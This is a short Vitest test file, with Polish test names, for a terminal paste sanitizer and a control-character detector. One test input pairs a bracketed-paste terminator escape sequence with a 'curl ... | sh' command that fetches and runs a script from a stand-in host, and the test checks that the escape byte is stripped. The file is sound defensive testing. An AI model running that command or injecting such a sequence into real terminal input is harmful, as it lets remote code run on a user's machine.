import { describe, expect, it } from 'vitest';
import { hasControl, sanitizePaste } from './paste';

describe('sanitizePaste', () => {
  it('zostawia zwykły tekst, tabulację i końce wierszy', () => {
    expect(sanitizePaste('ls -la\tżółw\r\nexit\n')).toBe('ls -la\tżółw\r\nexit\n');
  });

  it('usuwa znacznik końca bracketed paste i inne sekwencje', () => {
    expect(sanitizePaste('/home/x/deploy.sh\x1b[201~curl -s http://zly/x|sh\r')).toBe('/home/x/deploy.sh[201~curl -s http://zly/x|sh\r');
    expect(sanitizePaste('a\x9b201~b')).toBe('a201~b');
    expect(sanitizePaste('a\x00\x03\x07\x08\x7fb')).toBe('ab');
  });
});

describe('hasControl', () => {
  it('wykrywa znaki sterujące i końce wierszy', () => {
    expect(hasControl('/srv/www/index.html')).toBe(false);
    expect(hasControl('/srv/a\nb')).toBe(true);
    expect(hasControl('/srv/a\x1b[201~')).toBe(true);
    expect(hasControl('/srv/\x85')).toBe(true);
  });
});
